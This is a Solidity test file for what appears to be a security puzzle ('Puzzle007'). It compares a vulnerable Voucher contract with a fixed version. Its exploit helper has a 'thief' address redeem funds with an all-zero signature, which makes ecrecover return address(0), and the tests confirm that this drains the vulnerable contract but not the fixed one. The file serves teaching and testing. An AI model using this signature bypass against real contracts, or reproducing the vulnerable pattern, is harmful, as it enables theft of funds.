// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import {Voucher} from "../src/Voucher.sol";
import {VoucherFixed} from "../src/VoucherFixed.sol";
interface Vm { function prank(address) external; function prank(address, address) external; function deal(address, uint256) external; function addr(uint256) external returns (address); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
interface IV { function setSigner(address) external; function redeem(uint8, bytes32, bytes32) external; }
contract Puzzle007Test {
    address thief = address(0xBAD);
    function _deploy(bool f) internal returns (IV x) { x = f ? IV(address(new VoucherFixed())) : IV(address(new Voucher())); vm.deal(address(x), 10 ether); }
    function _exploit(IV x) internal { vm.prank(thief); x.redeem(0, bytes32(0), bytes32(0)); } // garbage signature -> ecrecover returns address(0)
    function test_exploitWorksOnVulnerable() public { IV x = _deploy(false); _exploit(x); require(thief.balance == 1 ether, "redeemed with a garbage signature"); }
    function test_exploitFailsOnFixed() public { IV x = _deploy(true); try this.exploitExt(x) {} catch {} require(thief.balance == 0, "rejected"); }
    function exploitExt(IV x) external { _exploit(x); }
    function _normal(IV x) internal { uint256 pk = 0x777; x.setSigner(vm.addr(pk)); address u = address(0xB0B); (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, keccak256(abi.encodePacked(address(x), u))); vm.prank(u); x.redeem(v, r, s); require(u.balance == 1 ether, "ok"); }
    function test_normalUseVulnerable() public { _normal(_deploy(false)); }
    function test_normalUseFixed() public { _normal(_deploy(true)); }
}
